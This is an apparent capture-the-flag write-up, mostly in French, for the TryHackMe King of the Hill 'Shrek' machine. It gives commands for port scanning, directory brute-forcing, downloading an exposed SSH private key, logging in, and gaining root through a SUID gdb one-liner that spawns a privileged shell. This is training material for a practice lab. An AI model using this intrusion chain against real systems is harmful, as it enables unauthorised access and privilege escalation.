# TRYHACKME KOTH ( KING OF THE HILL ) : SHREK

### Challenge yourself to secure your digital throne against numerous adversaries in this interactive and competitive hacking game



#### 1 . RECONNAISSANCE — IDENTIFICATION DES PORTS OUVERTS( NMAP,RUSTSCAN,MASSCAN)

```bash 
nmap -p- -T4 --min-rate 1000 $IP
```

!['SCAN PORT'](IMAGES/scanr.png)



#### 2 . ÉNUMÉRATION WEB — RECHERCHE DE RÉPERTOIRES AVEC GOBUSTER

```bash
gobuster dir -u http://$IP -w /usr/share/wordlists/dirb/common.txt -x bak,js,txt,php
```


!['GOBUSTE'](IMAGES/gob_result.png)



#### 3. ACCÈS INITIAL — RÉCUPÉRATION DE LA CLÉ PRIVÉE RSA


```bash
curl http://10.10.224.198/robots.txt
curl http://10.10.224.198/Cpxtpt2hWCee9VFa.txt -o id_rsa
```

!['RSA KEY'](IMAGES/get_rsa_key.png)



#### 4 . AUTHENTIFICATION SSH — CONNEXION À LA MACHINE

```bash
chmod 600 id_rsa
ssh -i id_rsa shrek@$IP
```

!['CONN'](IMAGES/4.png)



#### 5. ÉNUMÉRATION DES PRIVILÈGES — RECHERCHE DES BINAIRES SUID

```bash
find / -type f -perm -4000 2>/dev/null
```

!['SUID'](IMAGES/5.png)



#### 5. ÉNUMÉRATION DES PRIVILÈGES — RECHERCHE DES BINAIRES SUID

```bash
gdb -nx -ex 'python import os; os.execl("/bin/sh", "sh", "-p")' -ex quit
```
!['GDB'](IMAGES/6.png)


### AND NOW YOU ARE ROOT
